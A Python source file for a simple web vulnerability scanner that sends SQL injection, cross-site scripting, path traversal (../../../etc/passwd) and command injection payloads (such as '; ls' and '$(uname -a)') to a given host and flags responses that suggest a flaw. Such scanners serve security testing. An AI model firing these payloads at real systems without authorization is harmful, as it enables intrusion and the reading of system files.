import re

class VulnerabilityScanner:
    def __init__(self, connector, logger=None):
        self.connector = connector
        self.logger = logger
        
        self.sql_payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "admin' --",
            "' UNION SELECT NULL--",
            "1' AND '1'='1"
        ]
        
        self.xss_payloads = [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "javascript:alert(1)",
            "<svg onload=alert(1)>",
            "'-confirm(1)-'"
        ]
        
        self.sql_indicators = [
            'sql syntax',
            'mysql_fetch',
            'syntax error',
            'unclosed quotation',
            'quoted string',
            'database error',
            'warning: mysql',
            'pg_query',
            'odbc_exec'
        ]
        
        self.xss_indicators = [
            '<script>alert(1)</script>',
            'onerror=alert',
            'javascript:alert'
        ]
    
    def test_sql_injection(self, host, port, path, param='id'):
        vulnerabilities = []
        
        for payload in self.sql_payloads:
            try:
                test_path = f"{path}?{param}={payload}"
                
                sock = self.connector.create_connection(host, port, timeout=10)
                sock.settimeout(10)
                
                request = f"GET {test_path} HTTP/1.1\r\n"
                request += f"Host: {host}\r\n"
                request += "User-Agent: Mozilla/5.0\r\n"
                request += "Connection: close\r\n\r\n"
                
                sock.sendall(request.encode())
                
                response = b''
                while True:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    response += chunk
                    if len(response) > 50000:
                        break
                
                sock.close()
                
                response_str = response.decode('utf-8', errors='ignore').lower()
                
                for indicator in self.sql_indicators:
                    if indicator in response_str:
                        vulnerabilities.append({
                            'type': 'SQL Injection',
                            'severity': 'HIGH',
                            'payload': payload,
                            'indicator': indicator,
                            'path': test_path
                        })
                        break
            
            except Exception as e:
                if self.logger:
                    self.logger.debug(f"SQLi test error: {e}")
        
        return vulnerabilities
    
    def test_xss(self, host, port, path, param='q'):
        vulnerabilities = []
        
        for payload in self.xss_payloads:
            try:
                test_path = f"{path}?{param}={payload}"
                
                sock = self.connector.create_connection(host, port, timeout=10)
                sock.settimeout(10)
                
                request = f"GET {test_path} HTTP/1.1\r\n"
                request += f"Host: {host}\r\n"
                request += "User-Agent: Mozilla/5.0\r\n"
                request += "Connection: close\r\n\r\n"
                
                sock.sendall(request.encode())
                
                response = b''
                while True:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    response += chunk
                    if len(response) > 50000:
                        break
                
                sock.close()
                
                response_str = response.decode('utf-8', errors='ignore')
                
                if payload in response_str or any(ind in response_str for ind in self.xss_indicators):
                    vulnerabilities.append({
                        'type': 'Cross-Site Scripting (XSS)',
                        'severity': 'HIGH',
                        'payload': payload,
                        'path': test_path,
                        'reflected': True
                    })
            
            except Exception as e:
                if self.logger:
                    self.logger.debug(f"XSS test error: {e}")
        
        return vulnerabilities
    
    def test_path_traversal(self, host, port, path):
        vulnerabilities = []
        
        traversal_payloads = [
            '../../../etc/passwd',
            '..\\..\\..\\windows\\win.ini',
            '....//....//....//etc/passwd',
            '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd'
        ]
        
        indicators = ['root:', '[boot loader]', '[extensions]']
        
        for payload in traversal_payloads:
            try:
                test_path = f"{path}?file={payload}"
                
                sock = self.connector.create_connection(host, port, timeout=10)
                sock.settimeout(10)
                
                request = f"GET {test_path} HTTP/1.1\r\n"
                request += f"Host: {host}\r\n"
                request += "Connection: close\r\n\r\n"
                
                sock.sendall(request.encode())
                
                response = b''
                while True:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    response += chunk
                    if len(response) > 50000:
                        break
                
                sock.close()
                
                response_str = response.decode('utf-8', errors='ignore')
                
                for indicator in indicators:
                    if indicator in response_str:
                        vulnerabilities.append({
                            'type': 'Path Traversal',
                            'severity': 'CRITICAL',
                            'payload': payload,
                            'indicator': indicator,
                            'path': test_path
                        })
                        break
            
            except Exception as e:
                if self.logger:
                    self.logger.debug(f"Path traversal test error: {e}")
        
        return vulnerabilities
    
    def test_command_injection(self, host, port, path, param='cmd'):
        vulnerabilities = []
        
        cmd_payloads = [
            '; ls',
            '| whoami',
            '`id`',
            '$(uname -a)',
            '& ipconfig'
        ]
        
        indicators = ['uid=', 'gid=', 'Windows IP Configuration', 'total', 'drwx']
        
        for payload in cmd_payloads:
            try:
                test_path = f"{path}?{param}={payload}"
                
                sock = self.connector.create_connection(host, port, timeout=10)
                sock.settimeout(10)
                
                request = f"GET {test_path} HTTP/1.1\r\n"
                request += f"Host: {host}\r\n"
                request += "Connection: close\r\n\r\n"
                
                sock.sendall(request.encode())
                
                response = b''
                while True:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    response += chunk
                    if len(response) > 50000:
                        break
                
                sock.close()
                
                response_str = response.decode('utf-8', errors='ignore')
                
                for indicator in indicators:
                    if indicator in response_str:
                        vulnerabilities.append({
                            'type': 'Command Injection',
                            'severity': 'CRITICAL',
                            'payload': payload,
                            'indicator': indicator,
                            'path': test_path
                        })
                        break
            
            except Exception as e:
                if self.logger:
                    self.logger.debug(f"Command injection test error: {e}")
        
        return vulnerabilities
    
    def scan(self, host, port=80, paths=['/'], test_sqli=True, test_xss=True, test_traversal=True, test_cmdi=True):
        all_vulnerabilities = []
        
        for path in paths:
            if test_sqli:
                sqli_vulns = self.test_sql_injection(host, port, path)
                all_vulnerabilities.extend(sqli_vulns)
            
            if test_xss:
                xss_vulns = self.test_xss(host, port, path)
                all_vulnerabilities.extend(xss_vulns)
            
            if test_traversal:
                traversal_vulns = self.test_path_traversal(host, port, path)
                all_vulnerabilities.extend(traversal_vulns)
            
            if test_cmdi:
                cmdi_vulns = self.test_command_injection(host, port, path)
                all_vulnerabilities.extend(cmdi_vulns)
        
        severity_counts = {'CRITICAL': 0, 'HIGH': 0, 'MEDIUM': 0, 'LOW': 0}
        for vuln in all_vulnerabilities:
            severity = vuln.get('severity', 'LOW')
            severity_counts[severity] += 1
        
        return {
            'vulnerabilities': all_vulnerabilities,
            'total_found': len(all_vulnerabilities),
            'severity_counts': severity_counts
        }
